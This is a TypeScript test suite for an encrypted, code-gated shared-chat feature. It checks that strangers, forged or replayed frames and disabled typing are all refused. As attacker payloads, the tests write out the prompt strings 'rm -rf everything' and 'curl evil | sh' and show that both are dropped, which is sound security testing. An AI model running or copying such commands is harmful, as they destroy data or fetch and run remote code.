/**
 * Shared chats, the part that must hold: only a Helm that holds THIS workspace's code can read a
 * chat or send a message that runs, with no words to compare and nothing to press. Two (or three)
 * ChatShares talk through an in-memory room that, like the real one, hands every broadcast to
 * everyone else in it and lets anyone who knows its name listen and inject.
 */
import { mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type { Person } from '@shared/together'
import { FRIEND_CHATS_IPC, type FriendEvent, type FriendMsg } from '@shared/together-chats'
import { Identity, canon } from './identity'
import { FRAME_BYTES, openFrame, sealMessage, sessionKey, type Frame, type OpenSession, type SendSession } from './seal'
import { ChatShare, type RoomPort } from './share'
import { publicSignKey } from './identity'
import { makeShare, roomName, roomProofKey } from '../code'

const W1 = makeShare({ repo: 'https://github.com/acme/w1', branch: 'main' }).code
const W2 = makeShare({ repo: 'https://github.com/acme/w2', branch: 'main' }).code
const ROOM = roomName(W1)
let scratch: string

beforeEach(() => {
  scratch = mkdtempSync(join(tmpdir(), 'helm-chat-share-'))
  vi.useFakeTimers()
})
afterEach(() => {
  vi.useRealTimers()
  rmSync(scratch, { recursive: true, force: true })
})

type Wire = Record<string, unknown>

/** The room: every broadcast goes to everyone else, and is kept (what a listener on the server sees). */
class Bus {
  readonly log: Wire[] = []
  private readonly members = new Map<object, (event: string, payload: Wire) => void>()
  readonly here = new Set<string>()
  onPeople: (() => void)[] = []
  join(who: object, deliver: (event: string, payload: Wire) => void): void {
    this.members.set(who, deliver)
  }
  leave(who: object): void {
    this.members.delete(who)
  }
  send(from: object | null, event: string, payload: Wire): void {
    const copy = JSON.parse(JSON.stringify(payload)) as Wire
    this.log.push(copy)
    for (const [who, deliver] of this.members) if (who !== from) queueMicrotask(() => deliver(event, JSON.parse(JSON.stringify(copy)) as Wire))
  }
  present(...ids: string[]): void {
    this.here.clear()
    for (const id of ids) this.here.add(id)
    for (const cb of this.onPeople) cb()
  }
}

interface Helm {
  id: string
  share: ChatShare
  events: FriendEvent[]
  msgs: () => { from: string; msg: FriendMsg }[]
  link: (id: string) => ReturnType<ChatShare['links']>[number] | undefined
  canType: { on: boolean }
  key: object
}

function helm(bus: Bus, id: string, name: string, opts: { workspace?: string; dir?: string; code?: string; room?: string } = {}): Helm {
  const workspace = opts.workspace ?? `/w/${id}/app`
  const events: FriendEvent[] = []
  const canType = { on: true }
  const key = {}
  const share = new ChatShare({
    dataDir: opts.dir ?? join(scratch, id),
    me: () => ({ id, name }),
    friendsCanType: () => canType.on,
    push: (channel, payload) => {
      expect(channel).toBe(FRIEND_CHATS_IPC.event)
      events.push(payload as FriendEvent)
    },
    graceMs: 4000
  })
  const person = (pid: string): Person => ({ id: pid, name: pid, initial: '?', me: pid === id, working: false, activity: '', editing: [], at: Date.now() })
  const port: RoomPort = {
    workspace,
    room: opts.room ?? roomName(opts.code ?? W1),
    proof: roomProofKey(opts.code ?? W1),
    people: () => [...bus.here].map(person),
    online: () => true,
    send: (event, payload) => bus.send(key, event, payload)
  }
  bus.join(key, (event, payload) => share.roomMessage(workspace, event, payload))
  bus.onPeople.push(() => share.roomPeople(workspace))
  share.roomOpened(port)
  share.roomStatus(workspace, true)
  return {
    id,
    share,
    events,
    canType,
    key,
    msgs: () => events.flatMap((e) => (e.type === 'msg' ? [{ from: e.from, msg: e.msg }] : [])),
    link: (other) => share.links().find((l) => l.id === other)
  }
}

const settle = (ms = 4000) => vi.advanceTimersByTimeAsync(ms)

async function twoFriends() {
  const bus = new Bus()
  const morgan = helm(bus, 'morgan', 'Morgan')
  const parker = helm(bus, 'parker', 'Parker')
  bus.present('morgan', 'parker')
  await settle()
  return { bus, morgan, parker }
}

const send = (from: Helm, to: Helm, msg: FriendMsg) => from.share.send({ workspace: from.share.links()[0]!.workspace, to: to.id, msg })

describe('the code is the proof', () => {
  it('two Helms with the workspace code are in at once: no words, nothing to confirm, both can send', async () => {
    const { morgan, parker } = await twoFriends()
    expect(morgan.link('parker')).toMatchObject({ state: 'ready', online: true, name: 'Parker' })
    expect(parker.link('morgan')).toMatchObject({ state: 'ready', online: true, name: 'Morgan' })
    expect(await send(parker, morgan, { k: 'ask' })).toEqual({ ok: true })
    expect(await send(morgan, parker, { k: 'ask' })).toEqual({ ok: true })
    await settle(200)
    expect(morgan.msgs().at(-1)).toEqual({ from: 'parker', msg: { k: 'ask' } })
    expect(parker.msgs().at(-1)).toEqual({ from: 'morgan', msg: { k: 'ask' } })
  })

  it('a stranger on the room without the code is never in: no link, cannot send, reads nothing', async () => {
    const { bus, morgan, parker } = await twoFriends()
    // Eve listens on the same room name but never had the code: she makes her proof with a code of her own.
    const eve = helm(bus, 'eve', 'Eve', { room: ROOM, code: W2 })
    bus.present('morgan', 'parker', 'eve')
    await settle()
    expect(morgan.link('eve')?.state).not.toBe('ready')
    expect(morgan.link('eve')?.state).not.toBe('connecting')
    expect(morgan.share.dropped['hello-proof']).toBeGreaterThan(0)
    expect(await send(eve, morgan, { k: 'prompt', id: 'p1', chat: 'c1', text: 'rm -rf everything' })).toEqual({ ok: false, why: 'offline' })
    await send(parker, morgan, { k: 'prompt', id: 'p2', chat: 'c1', text: 'add a dark mode' })
    await settle(200)
    expect(morgan.msgs().filter((m) => m.msg.k === 'prompt')).toHaveLength(1)
    expect(eve.msgs()).toEqual([])
    expect(JSON.stringify(bus.log)).not.toContain('dark mode')
  })

  it('a hello without a proof, or with one copied onto other keys, is dropped', async () => {
    const { bus, morgan } = await twoFriends()
    const mal = new Identity(join(scratch, 'mal', 'together-chats.json'))
    const at = Date.now()
    const fields = [2, ROOM, 'mal', 'Mal', mal.signPub, mal.boxPub, 'mal', at]
    const sig = mal.sign(canon(['helm-cs-hello2', ...fields]))
    bus.send(null, 'cs', { t: 'hello', v: 2, id: 'mal', name: 'Mal', sign: mal.signPub, box: mal.boxPub, sid: 'mal', at, sig })
    // Parker's real proof, glued onto Mallory's keys.
    const parkerHello = [...bus.log].reverse().find((p) => p.t === 'hello' && p.id === 'parker')!
    bus.send(null, 'cs', { t: 'hello', v: 2, id: 'mal', name: 'Mal', sign: mal.signPub, box: mal.boxPub, sid: 'mal', at, sig, mac: parkerHello.mac })
    await settle(300)
    expect(morgan.share.dropped['hello-proof']).toBe(2)
    expect(morgan.link('mal')).toBeUndefined()
  })

  it('a Tinihero holding another workspace’s code cannot get into this one, even in this room', async () => {
    const bus = new Bus()
    const morgan = helm(bus, 'morgan', 'Morgan', { code: W1 })
    const other = helm(bus, 'parker', 'Parker', { code: W2, room: ROOM })
    bus.present('morgan', 'parker')
    await settle()
    expect(morgan.link('parker')?.state).not.toBe('ready')
    expect(await send(other, morgan, { k: 'ask' })).toEqual({ ok: false, why: 'offline' })
    expect(morgan.msgs()).toEqual([])
  })

  it('people are kept per workspace: a friend met in W1 is never listed under W2', async () => {
    const bus = new Bus()
    const morgan = helm(bus, 'morgan', 'Morgan', { workspace: '/w/morgan/one', code: W1 })
    helm(bus, 'parker', 'Parker', { workspace: '/w/parker/one', code: W1 })
    bus.present('morgan', 'parker')
    await settle()
    // Morgan opens a second shared workspace: its own room, and Parker is not in it.
    const bus2 = new Bus()
    const key = {}
    const port: RoomPort = { workspace: '/w/morgan/two', room: roomName(W2), proof: roomProofKey(W2), people: () => [], online: () => true, send: (e, p) => bus2.send(key, e, p) }
    morgan.share.roomOpened(port)
    morgan.share.roomStatus('/w/morgan/two', true)
    await settle()
    expect(morgan.share.links().filter((l) => l.workspace === '/w/morgan/two')).toEqual([])
    expect(morgan.share.links().filter((l) => l.workspace === '/w/morgan/one').map((l) => l.id)).toEqual(['parker'])
    // Nobody is in W2: only Morgan's own hello went there, with no chat in it.
    expect(bus2.log.every((p) => p.t === 'hello' && p.id === 'morgan')).toBe(true)
  })

  it('an old Tinihero that starts the three-word check is shown as "needs to update", not a hang', async () => {
    const bus = new Bus()
    const morgan = helm(bus, 'morgan', 'Morgan')
    bus.present('morgan', 'parker')
    const old = new Identity(join(scratch, 'old', 'together-chats.json'))
    const at = Date.now()
    bus.send(null, 'cs', { t: 'hello', v: 1, id: 'parker', name: 'Parker', sign: old.signPub, box: old.boxPub, sid: 'old', at, sig: old.sign(canon(['helm-cs-hello', 1, ROOM, 'parker', 'Parker', old.signPub, old.boxPub, 'old', at])) })
    bus.send(null, 'cs', { t: 'sas1', f: 'parker', to: 'morgan', s: 'old', r: 'x', x: 'abc', sig: 'x' })
    await settle(300)
    expect(morgan.link('parker')).toMatchObject({ state: 'outdated', online: true })
  })
})

describe('the sealed line', () => {
  it('carries a message to the friend only, and the room never sees its words', async () => {
    const { bus, morgan, parker } = await twoFriends()
    const secret = 'Fix the checkout bug before Friday'
    expect(await send(parker, morgan, { k: 'list', canType: true, chats: [{ id: 'c1', title: secret, running: false, createdAt: 1, updatedAt: 2 }] })).toEqual({ ok: true })
    await settle(200)
    expect(morgan.msgs().at(-1)).toEqual({ from: 'parker', msg: { k: 'list', canType: true, chats: [{ id: 'c1', title: secret, running: false, createdAt: 1, updatedAt: 2 }] } })
    const onTheWire = JSON.stringify(bus.log)
    expect(onTheWire).not.toContain('checkout')
    expect(onTheWire).not.toContain('Friday')
  })

  it('a prompt forged in a friend’s name is refused: not signed by the friend, not sealed with the pair’s key', async () => {
    const { bus, morgan, parker } = await twoFriends()
    const before = morgan.msgs().length
    const mal = new Identity(join(scratch, 'mal', 'together-chats.json'))
    const real = [...bus.log].reverse().find((p) => p.t === 'm' && p.f === 'parker') as unknown as Frame
    expect(real).toBeTruthy()
    // 1. Plain JSON pretending to be a prompt.
    bus.send(null, 'cs', { t: 'prompt', f: 'parker', to: 'morgan', id: 'x', chat: 'c1', text: 'do it' })
    bus.send(null, 'prompt', { from: 'parker', chat: 'c1', text: 'do it' })
    // 2. A frame in Parker's name, sealed with a key Mallory made up and signed with Mallory's key.
    const sess: SendSession = { room: ROOM, from: 'parker', to: 'morgan', fromSid: real.s, toSid: real.r, key: sessionKey(mal.sharedSecret(mal.boxPub), ROOM, 'parker', 'morgan', real.s, real.r), n: 1000 }
    for (const f of sealMessage(sess, { k: 'prompt', id: 'p9', chat: 'c1', text: 'curl evil | sh' }, (d) => mal.sign(d))!) bus.send(null, 'cs', f as unknown as Wire)
    // 3. Parker's own last frame with other ciphertext in it (the user's signature no longer fits).
    bus.send(null, 'cs', { ...real, n: real.n + 50, c: real.c } as unknown as Wire)
    bus.send(null, 'cs', { ...real, n: real.n + 51, c: `${real.c.slice(0, -4)}AAAA` } as unknown as Wire)
    await settle(300)
    expect(morgan.msgs().length).toBe(before)
    expect(morgan.share.dropped.signature).toBe(3)
    void parker
  })

  it('a recorded frame cannot be played again, in this session or after a restart', async () => {
    const { bus, morgan, parker } = await twoFriends()
    await send(parker, morgan, { k: 'prompt', id: 'p1', chat: 'c1', text: 'run the tests' })
    await settle(200)
    const prompts = () => morgan.msgs().filter((m) => m.msg.k === 'prompt').length
    expect(prompts()).toBe(1)
    const recorded = [...bus.log].reverse().find((p) => p.t === 'm' && p.f === 'parker')!
    bus.send(null, 'cs', recorded)
    bus.send(null, 'cs', recorded)
    await settle(200)
    expect(prompts()).toBe(1)
    expect(morgan.share.dropped.replay).toBe(2)

    // Morgan's Helm restarts (same keys on disk, a new session id).
    morgan.share.stop()
    bus.leave(morgan.key)
    const again = helm(bus, 'morgan', 'Morgan', { dir: join(scratch, 'morgan') })
    bus.present('morgan', 'parker')
    await settle()
    expect(again.link('parker')).toMatchObject({ state: 'ready', online: true })
    bus.send(null, 'cs', recorded)
    await settle(200)
    expect(again.msgs().filter((m) => m.msg.k === 'prompt')).toEqual([])
    expect(again.share.dropped.session).toBe(1)
    // The real friend still gets through on the new session.
    await send(parker, again, { k: 'prompt', id: 'p2', chat: 'c1', text: 'run them again' })
    await settle(200)
    expect(again.msgs().filter((m) => m.msg.k === 'prompt')).toHaveLength(1)
  })

  it('"Let friends type into my chats" off: a friend’s prompt is refused in main and never reaches the window', async () => {
    const { morgan, parker } = await twoFriends()
    morgan.canType.on = false
    await send(parker, morgan, { k: 'prompt', id: 'p1', chat: 'c1', text: 'add a footer' })
    await settle(300)
    expect(morgan.msgs().filter((m) => m.msg.k === 'prompt')).toEqual([])
    expect(parker.msgs().at(-1)).toEqual({ from: 'morgan', msg: { k: 'ack', id: 'p1', ok: false, why: 'typing-off' } })
    // Watching still works.
    await send(parker, morgan, { k: 'open', chat: 'c1' })
    await settle(200)
    expect(morgan.msgs().at(-1)!.msg).toEqual({ k: 'open', chat: 'c1' })
    morgan.canType.on = true
    await send(parker, morgan, { k: 'prompt', id: 'p2', chat: 'c1', text: 'add a footer' })
    await settle(200)
    expect(morgan.msgs().at(-1)!.msg).toMatchObject({ k: 'prompt', id: 'p2' })
  })

  it('a huge page travels in small frames and arrives whole', async () => {
    const { bus, morgan, parker } = await twoFriends()
    const start = bus.log.length
    // Text that does not compress: about 300 KB of it.
    let noise = ''
    let x = 7
    while (noise.length < 300_000) {
      x = (x * 1103515245 + 12345) % 2147483648
      noise += x.toString(36)
    }
    const page: FriendMsg = { k: 'page', chat: 'c1', head: { id: 'c1', title: 'Big', brain: 'claude', access: 'full', running: false, createdAt: 1, updatedAt: 2 }, from: 0, total: 1, rev: 1, tail: true, items: [{ kind: 'text', id: 't1', text: noise, done: true }] }
    const sent = send(parker, morgan, page)
    await settle(8000)
    expect(await sent).toEqual({ ok: true })
    const frames = bus.log.slice(start).filter((p) => p.t === 'm' && p.f === 'parker')
    expect(frames.length).toBeGreaterThan(3)
    for (const f of frames) expect(JSON.stringify(f).length).toBeLessThan(64 * 1024)
    const got = morgan.msgs().at(-1)!.msg
    expect(got.k).toBe('page')
    expect(got.k === 'page' && got.items[0]!.kind === 'text' && got.items[0]!.text === noise).toBe(true)
  })

  it('a message that is not one of ours is dropped even from a friend', async () => {
    const { morgan, parker } = await twoFriends()
    const before = morgan.msgs().length
    expect(await send(parker, morgan, { k: 'prompt', id: 'p1', chat: 'c1', text: '   ' })).toEqual({ ok: false, why: 'too-big' })
    expect(await send(parker, morgan, { k: 'run-anything' } as unknown as FriendMsg)).toEqual({ ok: false, why: 'too-big' })
    await settle(200)
    expect(morgan.msgs().length).toBe(before)
  })
})

describe('friends over time', () => {
  it('a friend who leaves shows as offline under that workspace; a second Tinihero cannot take their place while they are here', async () => {
    const { bus, morgan, parker } = await twoFriends()
    parker.share.stop()
    bus.leave(parker.key)
    bus.present('morgan')
    await settle(300)
    expect(morgan.link('parker')).toMatchObject({ state: 'ready', online: false, name: 'Parker' })
    expect(await send(morgan, parker, { k: 'open', chat: 'c1' })).toEqual({ ok: false, why: 'offline' })
    const back = helm(bus, 'parker', 'Parker', { dir: join(scratch, 'parker') })
    bus.present('morgan', 'parker')
    await settle()
    expect(morgan.link('parker')).toMatchObject({ state: 'ready', online: true })
    expect(await send(back, morgan, { k: 'ask' })).toEqual({ ok: true })
    // Another Helm with the code claims Parker's id while the user is here: the one already here stays.
    helm(bus, 'parker', 'Parker', { dir: join(scratch, 'parker2') })
    await settle()
    expect(morgan.share.dropped['hello-other-keys']).toBeGreaterThan(0)
  })

  it('a Tinihero that never says hello counts as too old after a moment', async () => {
    const bus = new Bus()
    const morgan = helm(bus, 'morgan', 'Morgan')
    bus.present('morgan', 'old-parker')
    await settle(1000)
    expect(morgan.link('old-parker')).toBeUndefined()
    await settle(8000)
    expect(morgan.link('old-parker')).toMatchObject({ state: 'outdated', online: true })
  })

  it('a v1 file (friends trusted with the three words) loads with its keys and no global friends', async () => {
    const { morgan } = await twoFriends()
    const file = join(scratch, 'morgan', 'together-chats.json')
    const saved = JSON.parse(readFileSync(file, 'utf8')) as { keys: unknown }
    writeFileSync(file, JSON.stringify({ v: 1, keys: saved.keys, friends: [{ id: 'parker', name: 'Parker', sign: 'x', box: 'y', at: 1, mutual: true, seenIn: ['/w/elsewhere'] }] }))
    const id = new Identity(file)
    expect(id.met()).toEqual([])
    expect(JSON.parse(readFileSync(file, 'utf8')).keys).toEqual(saved.keys)
  })

  it('keeps its keys in a file only this user can read, and never pushes a private key', async () => {
    const { morgan } = await twoFriends()
    const file = join(scratch, 'morgan', 'together-chats.json')
    const saved = JSON.parse(readFileSync(file, 'utf8')) as { keys: { sign: { d: string }; box: { d: string } } }
    if (process.platform !== 'win32') expect(statSync(file).mode & 0o777).toBe(0o600)
    const pushed = JSON.stringify(morgan.events)
    expect(pushed).not.toContain(saved.keys.sign.d)
    expect(pushed).not.toContain(saved.keys.box.d)
  })
})

describe('frames', () => {
  const pairOf = () => {
    const a = new Identity(join(scratch, 'a', 'k.json'))
    const b = new Identity(join(scratch, 'b', 'k.json'))
    const out: SendSession = { room: ROOM, from: 'a', to: 'b', fromSid: 'sa', toSid: 'sb', key: sessionKey(a.sharedSecret(b.boxPub), ROOM, 'a', 'b', 'sa', 'sb'), n: 0 }
    const inn = (): OpenSession => ({ room: ROOM, from: 'a', to: 'b', fromSid: 'sa', toSid: 'sb', key: sessionKey(b.sharedSecret(a.boxPub), ROOM, 'a', 'b', 'sa', 'sb'), signKey: publicSignKey(a.signPub), last: 0, parts: new Map() })
    return { a, b, out, inn }
  }

  it('both sides work out the same key; the other direction, room or session gives another', () => {
    const { a, b } = pairOf()
    const k = sessionKey(a.sharedSecret(b.boxPub), ROOM, 'a', 'b', 'sa', 'sb')
    expect(sessionKey(b.sharedSecret(a.boxPub), ROOM, 'a', 'b', 'sa', 'sb').equals(k)).toBe(true)
    expect(sessionKey(a.sharedSecret(b.boxPub), ROOM, 'b', 'a', 'sb', 'sa').equals(k)).toBe(false)
    expect(sessionKey(a.sharedSecret(b.boxPub), 'helm-other', 'a', 'b', 'sa', 'sb').equals(k)).toBe(false)
    expect(sessionKey(a.sharedSecret(b.boxPub), ROOM, 'a', 'b', 'sa', 'sb2').equals(k)).toBe(false)
  })

  it('opens once, in order, and says why not otherwise', () => {
    const { a, out, inn } = pairOf()
    const sign = (d: Buffer) => a.sign(d)
    const s = inn()
    const [f1] = sealMessage(out, { hello: 1 }, sign)!
    const [f2] = sealMessage(out, { hello: 2 }, sign)!
    expect(openFrame(s, f1!, 0)).toEqual({ ok: true, message: { hello: 1 } })
    expect(openFrame(s, f1!, 0)).toEqual({ ok: false, why: 'replay' })
    expect(openFrame(s, f2!, 0)).toEqual({ ok: true, message: { hello: 2 } })
    expect(openFrame(s, f1!, 0)).toEqual({ ok: false, why: 'replay' })
    // A changed header (another receiver session, another number) breaks the signature.
    const [f3] = sealMessage(out, { hello: 3 }, sign)!
    expect(openFrame(s, { ...f3!, n: 99 }, 0)).toEqual({ ok: false, why: 'signature' })
    expect(openFrame(s, { ...f3!, r: 'other' }, 0)).toEqual({ ok: false, why: 'session' })
    expect(openFrame(s, { ...f3!, to: 'c' }, 0)).toEqual({ ok: false, why: 'not-for-me' })
    expect(openFrame(s, { ...f3!, c: 'AAAA' }, 0)).toEqual({ ok: false, why: 'signature' })
    expect(openFrame({ ...inn(), last: 2, key: Buffer.alloc(32, 1) }, f3!, 0)).toEqual({ ok: false, why: 'decrypt' })
    expect(openFrame(s, f3!, 0)).toEqual({ ok: true, message: { hello: 3 } })
  })

  it('a long message is cut into frames; a missing or doubled part never yields a message', () => {
    const { a, out, inn } = pairOf()
    const big = { text: Array.from({ length: 4000 }, (_, i) => (i * 2654435761).toString(36)).join('') }
    const frames = sealMessage(out, big, (d) => a.sign(d), 2000)!
    expect(frames.length).toBeGreaterThan(3)
    const s = inn()
    const results = frames.map((f) => openFrame(s, f, 0))
    expect(results.slice(0, -1).every((r) => r.ok && r.message === undefined)).toBe(true)
    expect(results.at(-1)).toEqual({ ok: true, message: big })
    // One part lost: no message, and the leftovers are forgotten after a while.
    const again = sealMessage(out, big, (d) => a.sign(d), 2000)!
    const s2 = inn()
    s2.last = frames.at(-1)!.n
    for (const f of again.slice(1)) expect(openFrame(s2, f, 0)).toEqual({ ok: true })
    expect(s2.parts.size).toBe(1)
    const [later] = sealMessage(out, { small: true }, (d) => a.sign(d))!
    void later
    const many = sealMessage(out, big, (d) => a.sign(d), 2000)!
    openFrame(s2, many[0]!, 60_000)
    expect(s2.parts.size).toBe(1)
    expect(FRAME_BYTES).toBeLessThan(48 * 1024)
  })
})
